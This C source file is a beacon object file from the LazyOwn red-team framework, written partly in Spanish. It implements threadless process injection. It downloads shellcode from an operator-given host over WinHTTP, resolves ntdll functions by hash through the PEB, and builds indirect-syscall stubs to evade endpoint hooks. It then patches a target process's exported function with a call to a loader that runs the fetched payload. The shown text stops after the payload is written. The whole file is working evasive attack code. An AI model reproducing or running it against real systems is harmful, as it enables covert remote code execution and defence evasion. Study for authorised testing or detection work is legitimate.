/*
 * This file is part of Black Basalt Beacon / LazyOwn.
 * SPDX-License-Identifier: LicenseRef-AGPL-NOAI-1.0
 *
 * Copyright (c) LazyOwn RedTeam 2025. All rights reserved.
 *
 * Licensed under the AGPLv3 plus the NOAI terms of the
 * AGPLv3 + NO ANTHROPIC + NO OPENAI + NO GOOGLE + NO XAI
 * License (AGPL-NOAI-1.0). See the LICENSE file in this
 * repository for the complete terms.
 */
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include "beacon.h"

// ================================
// IMPORTS DIRECTOS
// ================================
extern PVOID __imp_LoadLibraryA;
extern PVOID __imp_GetProcAddress;

// ================================
// TIPOS NECESARIOS
// ================================
typedef LONG NTSTATUS;
#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) ((NTSTATUS)(Status) >= 0)
#endif

typedef struct _CLIENT_ID {
    PVOID UniqueProcess;
    PVOID UniqueThread;
} CLIENT_ID, *PCLIENT_ID;

typedef struct _UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR Buffer;
} UNICODE_STRING, *PUNICODE_STRING;

typedef struct _OBJECT_ATTRIBUTES {
    ULONG Length;
    HANDLE RootDirectory;
    PUNICODE_STRING ObjectName;
    ULONG Attributes;
    PVOID SecurityDescriptor;
    PVOID SecurityQualityOfService;
} OBJECT_ATTRIBUTES, *POBJECT_ATTRIBUTES;

#define InitializeObjectAttributes(p, n, a, r, s) { \
    (p)->Length = sizeof(OBJECT_ATTRIBUTES); \
    (p)->RootDirectory = r; \
    (p)->Attributes = a; \
    (p)->ObjectName = n; \
    (p)->SecurityDescriptor = s; \
    (p)->SecurityQualityOfService = NULL; \
}

// ================================
// ESTRUCTURAS DE PEB (para _GetModuleHandle)
// ================================
typedef struct _PEB_LDR_DATA {
    BYTE       Reserved1[8];
    PVOID      Reserved2[3];
    LIST_ENTRY InMemoryOrderModuleList;
} PEB_LDR_DATA, *PPEB_LDR_DATA;

typedef struct _LDR_MODULE {
    LIST_ENTRY              InLoadOrderModuleList;
    LIST_ENTRY              InMemoryOrderModuleList;
    LIST_ENTRY              InInitializationOrderModuleList;
    PVOID                   BaseAddress;
    PVOID                   EntryPoint;
    ULONG                   SizeOfImage;
    UNICODE_STRING          FullDllName;
    UNICODE_STRING          BaseDllName;
    ULONG                   Flags;
    SHORT                   LoadCount;
    SHORT                   TlsIndex;
    LIST_ENTRY              HashTableEntry;
    ULONG                   TimeDateStamp;
} LDR_MODULE, *PLDR_MODULE;

typedef struct _PEB {
    BYTE                          Reserved1[2];
    BYTE                          BeingDebugged;
    BYTE                          Reserved2[1];
    PVOID                         Reserved3[2];
    PPEB_LDR_DATA                 Ldr;
    PVOID                         ProcessParameters;
    BYTE                          Reserved4[104];
    PVOID                         Reserved5[52];
    PVOID                         PostProcessInitRoutine;
    BYTE                          Reserved6[128];
    PVOID                         Reserved7[1];
    ULONG                         SessionId;
} PEB, *PPEB;

// ================================
// FUNCIONES AUXILIARES
// ================================
static void* my_memcpy(void* dst, const void* src, size_t len) {
    char* d = (char*)dst;
    const char* s = (const char*)src;
    while (len--) *d++ = *s++;
    return dst;
}

static int my_strlen(const char* str) {
    int len = 0;
    while (*str++) len++;
    return len;
}

static int my_atoi(const char* str) {
    int result = 0;
    while (*str >= '0' && *str <= '9') {
        result = result * 10 + (*str - '0');
        str++;
    }
    return result;
}

static void ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, char* func, char* host, int* port, char* shellcode_file) {
    char buf[256];
    if (alen >= sizeof(buf)) alen = sizeof(buf) - 1;
    my_memcpy(buf, args, alen);
    buf[alen] = 0;

    int i = 0, p = 0, d = 0, f = 0, h = 0, s = 0;

    while (buf[i] && buf[i] != '/' && p < 10) {
        if (buf[i] < '0' || buf[i] > '9') return;
        *pid = *pid * 10 + (buf[i++] - '0');
    }
    if (buf[i] != '/') return;
    i++;
    while (buf[i] && buf[i] != '/' && d < 63) dll[d++] = buf[i++];
    dll[d] = 0;
    if (buf[i] != '/') return;
    i++;
    while (buf[i] && buf[i] != '/' && f < 63) func[f++] = buf[i++];
    func[f] = 0;
    if (buf[i] != '/') return;
    i++;
    while (buf[i] && buf[i] != ':' && h < 63) host[h++] = buf[i++];
    host[h] = 0;
    if (buf[i] != ':') return;
    i++;
    while (buf[i] && buf[i] != '/' && p < 63) {
        if (buf[i] < '0' || buf[i] > '9') return;
        *port = *port * 10 + (buf[i++] - '0');
    }
    if (buf[i] != '/') return;
    i++;
    while (buf[i] && s < 63) shellcode_file[s++] = buf[i++];
    shellcode_file[s] = 0;
}

// ================================
// HASHING FNV-1a
// ================================
ULONG HashStringFowlerNollVoVariant1aA(LPCSTR String) {
    ULONG Hash = 0x6A6CCC06;
    while (*String) {
        Hash ^= (UCHAR)*String++;
        Hash *= 0x25EDE3FB;
    }
    return Hash;
}

ULONG HashStringFowlerNollVoVariant1aW(LPCWSTR String) {
    ULONG Hash = 0x6A6CCC06;
    while (*String) {
        Hash ^= (UCHAR)*String++;
        Hash *= 0x25EDE3FB;
    }
    return Hash;
}

// ================================
// RESOLUCIÓN MANUAL DE MÓDULOS Y FUNCIONES
// ================================
HMODULE _GetModuleHandle(ULONG dllHash) {
    PEB* peb = (PEB*)__readgsqword(0x60);
    PEB_LDR_DATA* ldr = peb->Ldr;
    LIST_ENTRY* head = &ldr->InMemoryOrderModuleList;
    LIST_ENTRY* next = head->Flink;

    while (next != head) {
        LDR_MODULE* module = (LDR_MODULE*)((PBYTE)next - 16);
        if (module->BaseDllName.Buffer != NULL) {
            if (dllHash == HashStringFowlerNollVoVariant1aW(module->BaseDllName.Buffer))
                return (HMODULE)module->BaseAddress;
        }
        next = next->Flink;
    }
    return NULL;
}

FARPROC _GetProcAddress(HMODULE dllBase, ULONG funcHash) {
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)dllBase;
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)((PBYTE)dos + dos->e_lfanew);
    IMAGE_EXPORT_DIRECTORY* exports = (IMAGE_EXPORT_DIRECTORY*)((PBYTE)dos + nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);

    if (exports->AddressOfNames != 0) {
        WORD* ordinals = (WORD*)((UINT_PTR)dllBase + exports->AddressOfNameOrdinals);
        DWORD* names = (DWORD*)((UINT_PTR)dllBase + exports->AddressOfNames);
        DWORD* functions = (DWORD*)((UINT_PTR)dllBase + exports->AddressOfFunctions);

        for (DWORD i = 0; i < exports->NumberOfNames; i++) {
            LPCSTR name = (LPCSTR)((UINT_PTR)dllBase + names[i]);
            if (HashStringFowlerNollVoVariant1aA(name) == funcHash) {
                return (FARPROC)((UINT_PTR)dllBase + functions[ordinals[i]]);
            }
        }
    }
    return NULL;
}

// ================================
// TIPOS DE NTAPI
// ================================
typedef NTSTATUS (NTAPI* typeNtOpenProcess)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, PCLIENT_ID);
typedef NTSTATUS (NTAPI* typeNtAllocateVirtualMemory)(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG);
typedef NTSTATUS (NTAPI* typeNtProtectVirtualMemory)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
typedef NTSTATUS (NTAPI* typeNtWriteVirtualMemory)(HANDLE, PVOID, PVOID, ULONG, PULONG);
typedef NTSTATUS (NTAPI* typeNtClose)(HANDLE);

// ================================
// DESCARGA (reutilizada de tu loader)
// ================================
typedef struct {
    LPVOID data;
    size_t len;
} DATA;

typedef void* HINTERNET;
#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY 0
#define WINHTTP_NO_PROXY_NAME NULL
#define WINHTTP_NO_PROXY_BYPASS NULL
#define WINHTTP_NO_REFERER NULL
#define WINHTTP_DEFAULT_ACCEPT_TYPES NULL
#define WINHTTP_NO_ADDITIONAL_HEADERS NULL
#define WINHTTP_NO_REQUEST_DATA NULL

DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtualAlloc_fn)(LPVOID, SIZE_T, DWORD, DWORD),
             BOOL (WINAPI *pVirtualFree_fn)(LPVOID, SIZE_T, DWORD)) {
    DATA data = {0};
    unsigned char* buffer = NULL;
    size_t buffer_capacity = 0;
    size_t buffer_size = 0;

    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;

    if (!pLoadLibraryA || !pGetProcAddress) {
        BeaconPrintf(CALLBACK_ERROR, "[-] GetData: __imp_LoadLibraryA o __imp_GetProcAddress es NULL\n");
        return data;
    }

    HMODULE hWinHttp = pLoadLibraryA("winhttp.dll");
    if (!hWinHttp) {
        return data;
    }

    typedef HINTERNET (WINAPI *pWinHttpOpen)(LPCWSTR, DWORD, LPCWSTR, LPCWSTR, DWORD);
    typedef HINTERNET (WINAPI *pWinHttpConnect)(HINTERNET, LPCWSTR, WORD, DWORD);
    typedef HINTERNET (WINAPI *pWinHttpOpenRequest)(HINTERNET, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR*, DWORD);
    typedef BOOL (WINAPI *pWinHttpSendRequest)(HINTERNET, LPCWSTR, DWORD, LPVOID, DWORD, DWORD, DWORD_PTR);
    typedef BOOL (WINAPI *pWinHttpReceiveResponse)(HINTERNET, LPVOID);
    typedef BOOL (WINAPI *pWinHttpQueryDataAvailable)(HINTERNET, LPDWORD);
    typedef BOOL (WINAPI *pWinHttpReadData)(HINTERNET, LPVOID, DWORD, LPDWORD);
    typedef BOOL (WINAPI *pWinHttpCloseHandle)(HINTERNET);
    typedef BOOL (WINAPI *pFreeLibrary)(HMODULE);

    pWinHttpOpen pWinHttpOpen_fn = (pWinHttpOpen)pGetProcAddress(hWinHttp, "WinHttpOpen");
    pWinHttpConnect pWinHttpConnect_fn = (pWinHttpConnect)pGetProcAddress(hWinHttp, "WinHttpConnect");
    pWinHttpOpenRequest pWinHttpOpenRequest_fn = (pWinHttpOpenRequest)pGetProcAddress(hWinHttp, "WinHttpOpenRequest");
    pWinHttpSendRequest pWinHttpSendRequest_fn = (pWinHttpSendRequest)pGetProcAddress(hWinHttp, "WinHttpSendRequest");
    pWinHttpReceiveResponse pWinHttpReceiveResponse_fn = (pWinHttpReceiveResponse)pGetProcAddress(hWinHttp, "WinHttpReceiveResponse");
    pWinHttpQueryDataAvailable pWinHttpQueryDataAvailable_fn = (pWinHttpQueryDataAvailable)pGetProcAddress(hWinHttp, "WinHttpQueryDataAvailable");
    pWinHttpReadData pWinHttpReadData_fn = (pWinHttpReadData)pGetProcAddress(hWinHttp, "WinHttpReadData");
    pWinHttpCloseHandle pWinHttpCloseHandle_fn = (pWinHttpCloseHandle)pGetProcAddress(hWinHttp, "WinHttpCloseHandle");

    if (!pWinHttpOpen_fn || !pWinHttpConnect_fn || !pWinHttpOpenRequest_fn || !pWinHttpSendRequest_fn ||
        !pWinHttpReceiveResponse_fn || !pWinHttpQueryDataAvailable_fn || !pWinHttpReadData_fn || !pWinHttpCloseHandle_fn) {
        goto cleanup_dll;
    }

    HINTERNET hSession = pWinHttpOpen_fn(L"LazyOwn-Downloader/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) goto cleanup_dll;

    HINTERNET hConnect = pWinHttpConnect_fn(hSession, whost, (WORD)port, 0);
    if (!hConnect) { pWinHttpCloseHandle_fn(hSession); goto cleanup_dll; }

    HINTERNET hRequest = pWinHttpOpenRequest_fn(hConnect, L"GET", wresource, NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, 0);
    if (!hRequest) { pWinHttpCloseHandle_fn(hConnect); pWinHttpCloseHandle_fn(hSession); goto cleanup_dll; }

    if (!pWinHttpSendRequest_fn(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0)) {
        pWinHttpCloseHandle_fn(hRequest); pWinHttpCloseHandle_fn(hConnect); pWinHttpCloseHandle_fn(hSession);
        goto cleanup_dll;
    }

    if (!pWinHttpReceiveResponse_fn(hRequest, NULL)) {
        pWinHttpCloseHandle_fn(hRequest); pWinHttpCloseHandle_fn(hConnect); pWinHttpCloseHandle_fn(hSession);
        goto cleanup_dll;
    }

    DWORD dwSize = 0;
    while (pWinHttpQueryDataAvailable_fn(hRequest, &dwSize) && dwSize > 0) {
        char* pszOutBuffer = (char*)pVirtualAlloc_fn(NULL, dwSize + 1, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!pszOutBuffer) break;

        DWORD dwDownloaded = 0;
        if (!pWinHttpReadData_fn(hRequest, pszOutBuffer, dwSize, &dwDownloaded)) {
            pVirtualFree_fn(pszOutBuffer, 0, MEM_RELEASE);
            break;
        }

        if (buffer_size + dwDownloaded > buffer_capacity) {
            size_t new_capacity = (buffer_size + dwDownloaded) * 2;
            unsigned char* new_buffer = (unsigned char*)pVirtualAlloc_fn(NULL, new_capacity, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
            if (!new_buffer) {
                pVirtualFree_fn(pszOutBuffer, 0, MEM_RELEASE);
                break;
            }
            if (buffer) {
                my_memcpy(new_buffer, buffer, buffer_size);
                pVirtualFree_fn(buffer, 0, MEM_RELEASE);
            }
            buffer = new_buffer;
            buffer_capacity = new_capacity;
        }

        my_memcpy(buffer + buffer_size, pszOutBuffer, dwDownloaded);
        buffer_size += dwDownloaded;
        pVirtualFree_fn(pszOutBuffer, 0, MEM_RELEASE);
        dwSize = 0;
    }

    if (buffer_size > 0) {
        data.data = pVirtualAlloc_fn(NULL, buffer_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (data.data) {
            my_memcpy(data.data, buffer, buffer_size);
            data.len = buffer_size;
        }
    }

    if (buffer) pVirtualFree_fn(buffer, 0, MEM_RELEASE);
    pWinHttpCloseHandle_fn(hRequest);
    pWinHttpCloseHandle_fn(hConnect);
    pWinHttpCloseHandle_fn(hSession);

cleanup_dll:
    if (hWinHttp) {
        HMODULE hKernel32 = pLoadLibraryA("kernel32.dll");
        if (hKernel32) {
            pFreeLibrary pFreeLibrary_fn = (pFreeLibrary)pGetProcAddress(hKernel32, "FreeLibrary");
            if (pFreeLibrary_fn) pFreeLibrary_fn(hWinHttp);
        }
    }
    return data;
}

// ================================
// SYSCALLS INDIRECTOS
// ================================
static BYTE* find_syscall_gadget(HMODULE mod) {
    if (!mod) return NULL;
    BYTE* base = (BYTE*)mod;
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return NULL;
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return NULL;
    IMAGE_SECTION_HEADER* sec = (IMAGE_SECTION_HEADER*)((BYTE*)&nt->OptionalHeader + nt->FileHeader.SizeOfOptionalHeader);
    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (!(sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
        BYTE* p = base + sec[i].VirtualAddress;
        DWORD sz = sec[i].Misc.VirtualSize ? sec[i].Misc.VirtualSize : sec[i].SizeOfRawData;
        for (DWORD j = 0; j + 3 <= sz; j++) {
            if (p[j] == 0x0F && p[j+1] == 0x05 && p[j+2] == 0xC3)
                return p + j;
        }
    }
    return NULL;
}

static DWORD get_ssn(BYTE* fn) {
    if (!fn) return 0;
    if (fn[0] == 0x4C && fn[1] == 0x8B && fn[2] == 0xD1 && fn[3] == 0xB8)
        return *(DWORD*)(fn + 4);
    for (int i = 0; i < 24; i++) {
        if (fn[i] == 0xB8) return *(DWORD*)(fn + i + 1);
    }
    return 0;
}

static void* build_indirect_stub(BYTE* buf, DWORD ssn, void* gadget) {
    BYTE* p = buf;
    // mov r10, rcx
    *p++ = 0x4C; *p++ = 0x8B; *p++ = 0xD1;
    // mov eax, ssn
    *p++ = 0xB8; my_memcpy(p, &ssn, 4); p += 4;
    // mov r11, gadget (must not clobber eax = ssn)
    *p++ = 0x49; *p++ = 0xBB; my_memcpy(p, &gadget, 8); p += 8;
    // jmp r11
    *p++ = 0x41; *p++ = 0xFF; *p++ = 0xE3;
    return buf;
}

// ================================
// BÚSQUEDA DE MEMORY HOLE
// ================================
UINT_PTR findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size, void* ntAlloc) {
    UINT_PTR remoteLdrAddr;
    BOOL foundMem = FALSE;
    NTSTATUS status;
    typeNtAllocateVirtualMemory pNtAllocateVirtualMemory = (typeNtAllocateVirtualMemory)ntAlloc;

    if (!pNtAllocateVirtualMemory) return 0;

    for (remoteLdrAddr = (exportAddr & 0xFFFFFFFFFFF70000ULL) - 0x70000000ULL;
         remoteLdrAddr < exportAddr + 0x70000000ULL;
         remoteLdrAddr += 0x10000) {
        PVOID addr = (PVOID)remoteLdrAddr;
        SIZE_T sz = size;
        status = pNtAllocateVirtualMemory(proc, &addr, 0, &sz, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READ);
        if (NT_SUCCESS(status)) {
            foundMem = TRUE;
            break;
        }
    }
    return foundMem ? (UINT_PTR)remoteLdrAddr : 0;
}

// ================================
// FUNCIÓN PRINCIPAL
// ================================
void go(char *args, int alen) {
    BeaconPrintf(CALLBACK_OUTPUT, "[THREADLESS] Iniciando...\n");

    DWORD pid = 0;
    char dll[64] = {0};
    char func[64] = {0};
    char host[64] = {0};
    int port = 0;
    char shellcode_file[64] = {0};

    ParseArgs(args, alen, &pid, dll, func, host, &port, shellcode_file);
    if (pid == 0 || my_strlen(dll) == 0 || my_strlen(func) == 0 || my_strlen(host) == 0 || port == 0 || my_strlen(shellcode_file) == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[THREADLESS] Argumentos inválidos\n");
        return;
    }

    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;

    HMODULE hKernel32 = pLoadLibraryA("kernel32.dll");
    if (!hKernel32) {
        BeaconPrintf(CALLBACK_ERROR, "[THREADLESS] No se pudo cargar kernel32.dll\n");
        return;
    }

    typedef int (WINAPI *pMultiByteToWideChar)(UINT, DWORD, LPCSTR, int, LPWSTR, int);
    typedef LPVOID (WINAPI *pVirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL (WINAPI *pVirtualFree_t)(LPVOID, SIZE_T, DWORD);

    pMultiByteToWideChar pMultiByteToWideChar_fn = (pMultiByteToWideChar)pGetProcAddress(hKernel32, "MultiByteToWideChar");
    pVirtualAlloc_t pVirtualAlloc_fn = (pVirtualAlloc_t)pGetProcAddress(hKernel32, "VirtualAlloc");
    pVirtualFree_t pVirtualFree_fn = (pVirtualFree_t)pGetProcAddress(hKernel32, "VirtualFree");

    if (!pMultiByteToWideChar_fn || !pVirtualAlloc_fn || !pVirtualFree_fn) {
        BeaconPrintf(CALLBACK_ERROR, "[THREADLESS] No se resolvieron APIs de kernel32\n");
        return;
    }

    wchar_t* whost = NULL;
    wchar_t* wshellcode = NULL;
    int len = pMultiByteToWideChar_fn(CP_UTF8, 0, host, -1, NULL, 0);
    if (len <= 0) goto cleanup;
    whost = (wchar_t*)pVirtualAlloc_fn(NULL, (size_t)len * sizeof(wchar_t), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!whost) goto cleanup;
    if (pMultiByteToWideChar_fn(CP_UTF8, 0, host, -1, whost, len) == 0) goto cleanup;

    len = pMultiByteToWideChar_fn(CP_UTF8, 0, shellcode_file, -1, NULL, 0);
    if (len <= 0) goto cleanup;
    wshellcode = (wchar_t*)pVirtualAlloc_fn(NULL, (size_t)len * sizeof(wchar_t), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!wshellcode) goto cleanup;
    if (pMultiByteToWideChar_fn(CP_UTF8, 0, shellcode_file, -1, wshellcode, len) == 0) goto cleanup;

    DATA shellcodeData = GetData(whost, port, wshellcode, pVirtualAlloc_fn, pVirtualFree_fn);
    if (!shellcodeData.data || shellcodeData.len == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[THREADLESS] Error al descargar shellcode\n");
        goto cleanup;
    }

    // Get address of target function
    HMODULE dllBase = _GetModuleHandle(HashStringFowlerNollVoVariant1aA(dll));
    if (dllBase == NULL) {
        BeaconPrintf(CALLBACK_ERROR, "[THREADLESS] Unable to locate base address of %s", dll);
        goto cleanup;
    }

    UINT_PTR exportAddress = (UINT_PTR)_GetProcAddress(dllBase, HashStringFowlerNollVoVariant1aA(func));
    if (exportAddress == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[THREADLESS] Unable to locate %s!%s", dll, func);
        goto cleanup;
    }

    // Get base address of ntdll, used for ntapi calls.
    HMODULE ntdllBase = _GetModuleHandle(0x467f5122); // HashStringNtdll
    if (!ntdllBase) {
        BeaconPrintf(CALLBACK_ERROR, "[THREADLESS] No se encontro ntdll.dll\n");
        goto cleanup;
    }

    BYTE* pOpenProcess = (BYTE*)_GetProcAddress(ntdllBase, 0xc9465091); // NtOpenProcess
    BYTE* pAllocateVM  = (BYTE*)_GetProcAddress(ntdllBase, 0xf7eb76b1); // NtAllocateVirtualMemory
    BYTE* pProtectVM   = (BYTE*)_GetProcAddress(ntdllBase, 0xae75b471); // NtProtectVirtualMemory
    BYTE* pWriteVM     = (BYTE*)_GetProcAddress(ntdllBase, 0x8513601);  // NtWriteVirtualMemory
    BYTE* pClose       = (BYTE*)_GetProcAddress(ntdllBase, 0xa3ec3880); // NtClose

    if (!pOpenProcess || !pAllocateVM || !pProtectVM || !pWriteVM || !pClose) {
        BeaconPrintf(CALLBACK_ERROR, "[THREADLESS] Unable to locate NTAPI functions from ntdll.dll");
        goto cleanup;
    }

    BYTE* gadget = find_syscall_gadget(ntdllBase);
    if (!gadget) {
        BeaconPrintf(CALLBACK_ERROR, "[THREADLESS] No se encontro gadget syscall;ret en ntdll\n");
        goto cleanup;
    }

    DWORD ssnOpen = get_ssn(pOpenProcess);
    DWORD ssnAlloc = get_ssn(pAllocateVM);
    DWORD ssnProtect = get_ssn(pProtectVM);
    DWORD ssnWrite = get_ssn(pWriteVM);
    DWORD ssnClose = get_ssn(pClose);
    if (!ssnOpen || !ssnAlloc || !ssnProtect || !ssnWrite || !ssnClose) {
        BeaconPrintf(CALLBACK_ERROR, "[THREADLESS] No se pudieron leer los SSN de ntdll\n");
        goto cleanup;
    }

    BYTE* stubs = (BYTE*)pVirtualAlloc_fn(NULL, 0x200, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!stubs) {
        BeaconPrintf(CALLBACK_ERROR, "[THREADLESS] VirtualAlloc para stubs fallo\n");
        goto cleanup;
    }
    typeNtOpenProcess pNtOpenProcess = (typeNtOpenProcess)build_indirect_stub(stubs + 0*32, ssnOpen, gadget);
    typeNtAllocateVirtualMemory pNtAllocateVirtualMemory = (typeNtAllocateVirtualMemory)build_indirect_stub(stubs + 1*32, ssnAlloc, gadget);
    typeNtProtectVirtualMemory pNtProtectVirtualMemory = (typeNtProtectVirtualMemory)build_indirect_stub(stubs + 2*32, ssnProtect, gadget);
    typeNtWriteVirtualMemory pNtWriteVirtualMemory = (typeNtWriteVirtualMemory)build_indirect_stub(stubs + 3*32, ssnWrite, gadget);
    typeNtClose pNtClose = (typeNtClose)build_indirect_stub(stubs + 4*32, ssnClose, gadget);

    // Get handle to target process
    HANDLE pHandle = NULL;
    CLIENT_ID ClientId;
    OBJECT_ATTRIBUTES ObjectAttributes;
    InitializeObjectAttributes(&ObjectAttributes, NULL, 0, NULL, NULL);
    ClientId.UniqueProcess = (HANDLE)(ULONG_PTR)pid;
    ClientId.UniqueThread = NULL;

    NTSTATUS status = pNtOpenProcess(&pHandle, PROCESS_ALL_ACCESS, &ObjectAttributes, &ClientId);
    if (!NT_SUCCESS(status)) {
        BeaconPrintf(CALLBACK_ERROR, "[THREADLESS] Unable to acquire handle to target process (pid: %d), status: 0x%lx", pid, status);
        goto cleanup;
    }

    // Locate memory hole for shellcode to reside in.
    UINT_PTR loaderAddress = findMemoryHole(pHandle, exportAddress, 128 + shellcodeData.len, pNtAllocateVirtualMemory);
    if (loaderAddress == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[THREADLESS] Unable to locate memory hole within 2G of export address");
        goto CLEANUP;
    }

    // Get original 8 bytes at export address
    UINT_PTR originalBytes = 0;
    for (int i = 0; i < 8; i++) ((BYTE*)&originalBytes)[i] = ((BYTE*)exportAddress)[i];

    // Shellcode loader stub
    char shellcodeLoader[] = {
        0x58, 0x48, 0x83, 0xE8, 0x05, 0x50, 0x51, 0x52, 0x41, 0x50,
        0x41, 0x51, 0x41, 0x52, 0x41, 0x53, 0x48, 0xB9, 0x88, 0x77,
        0x66, 0x55, 0x44, 0x33, 0x22, 0x11, 0x48, 0x89, 0x08, 0x48,
        0x83, 0xEC, 0x40, 0xE8, 0x11, 0x00, 0x00, 0x00, 0x48, 0x83,
        0xC4, 0x40, 0x41, 0x5B, 0x41, 0x5A, 0x41, 0x59, 0x41, 0x58,
        0x5A, 0x59, 0x58, 0xFF, 0xE0, 0x90
    };

    // Insert original bytes into stub
    for (int i = 0; i < 8; i++) {
        shellcodeLoader[18 + i] = ((char*)&originalBytes)[i];
    }

    // One-shot guard wrapper (runs once even if several threads hit the hook)
    UINT_PTR payloadAddr = loaderAddress + sizeof(shellcodeLoader) + 26;
    UINT_PTR flagAddr = (payloadAddr + shellcodeData.len + 7) & ~(UINT_PTR)7;
    UINT_PTR zero = 0;
    unsigned char wrapper[26];
    int wi = 0;
    wrapper[wi++] = 0x49; wrapper[wi++] = 0xBB; // mov r11, flagAddr
    my_memcpy(&wrapper[wi], &flagAddr, 8); wi += 8;
    wrapper[wi++] = 0x48; wrapper[wi++] = 0xC7; wrapper[wi++] = 0xC1; // mov rcx, 1
    wrapper[wi++] = 0x01; wrapper[wi++] = 0; wrapper[wi++] = 0; wrapper[wi++] = 0;
    wrapper[wi++] = 0x49; wrapper[wi++] = 0x87; wrapper[wi++] = 0x0B; // xchg [r11], rcx
    wrapper[wi++] = 0x48; wrapper[wi++] = 0x85; wrapper[wi++] = 0xC9; // test rcx, rcx
    wrapper[wi++] = 0x74; wrapper[wi++] = 0x01;                       // je +1
    wrapper[wi++] = 0xC3;                                             // ret

    // Change exportAddress memory to rwx
    SIZE_T regionSize = 8;
    ULONG oldProtect = 0;
    UINT_PTR targetRegion = exportAddress;
    status = pNtProtectVirtualMemory(pHandle, (PVOID*)&targetRegion, &regionSize, PAGE_EXECUTE_READWRITE, &oldProtect);
    if (!NT_SUCCESS(status)) {
        BeaconPrintf(CALLBACK_ERROR, "[THREADLESS] Unable to change page protections @ 0x%llx, status: 0x%lx", targetRegion, status);
        goto CLEANUP;
    }

    // Calculate call opcode
    UINT_PTR relativeLoaderAddress = loaderAddress - (exportAddress + 5);
    char callOpCode[] = { 0xe8, 0, 0, 0, 0 };
    for (int i = 0; i < 4; i++) {
        callOpCode[1 + i] = ((char*)&relativeLoaderAddress)[i];
    }

    ULONG bytesWritten = 0;
    targetRegion = exportAddress;
    status = pNtWriteVirtualMemory(pHandle, (PVOID)targetRegion, (PVOID)callOpCode, sizeof(callOpCode), &bytesWritten);
    if (!NT_SUCCESS(status) || bytesWritten != sizeof(callOpCode)) {
        BeaconPrintf(CALLBACK_ERROR, "[THREADLESS] Unable to write call opcode @ 0x%llx, status: 0x%lx", exportAddress, status);
        goto CLEANUP;
    }

    // Write payload region: stub + guard wrapper + payload + flag
    regionSize = 128 + shellcodeData.len;
    status = pNtProtectVirtualMemory(pHandle, (PVOID*)&loaderAddress, &regionSize, PAGE_READWRITE, &oldProtect);
    if (!NT_SUCCESS(status)) {
        BeaconPrintf(CALLBACK_ERROR, "[THREADLESS] Unable to change page protections @ 0x%llx, status: 0x%lx", loaderAddress, status);
        goto CLEANUP;
    }

    status = pNtWriteVirtualMemory(pHandle, (PVOID)loaderAddress, (PVOID)shellcodeLoader, sizeof(shellcodeLoader), &bytesWritten);
    if (!NT_SUCCESS(status) || bytesWritten != sizeof(shellcodeLoader)) {
        BeaconPrintf(CALLBACK_ERROR, "[THREADLESS] Unable to write loader stub @ 0x%llx, status: 0x%lx", loaderAddress, status);
        goto CLEANUP;
    }

    UINT_PTR wrapperAddr = loaderAddress + sizeof(shellcodeLoader);
    status = pNtWriteVirtualMemory(pHandle, (PVOID)wrapperAddr, (PVOID)wrapper, sizeof(wrapper), &bytesWritten);
    if (!NT_SUCCESS(status) || bytesWritten != sizeof(wrapper)) {
        BeaconPrintf(CALLBACK_ERROR, "[THREADLESS] Unable to write guard wrapper @ 0x%llx, status: 0x%lx", wrapperAddr, status);
        goto CLEANUP;
    }

    status = pNtWriteVirtualMemory(pHandle, (PVOID)payloadAddr, (PVOID)shellcodeData.data, (ULONG)shellcodeData.len, &bytesWritten);
    if (!NT_SUCCESS(status) || bytesWritten != shellcodeData.len) {
        BeaconPrintf(CALLBACK_ERROR, "[THREADLESS] Unable to write payload @ 0x%llx, status: 0x%lx", payloadAddr, status);
        goto CLEANUP;
    }

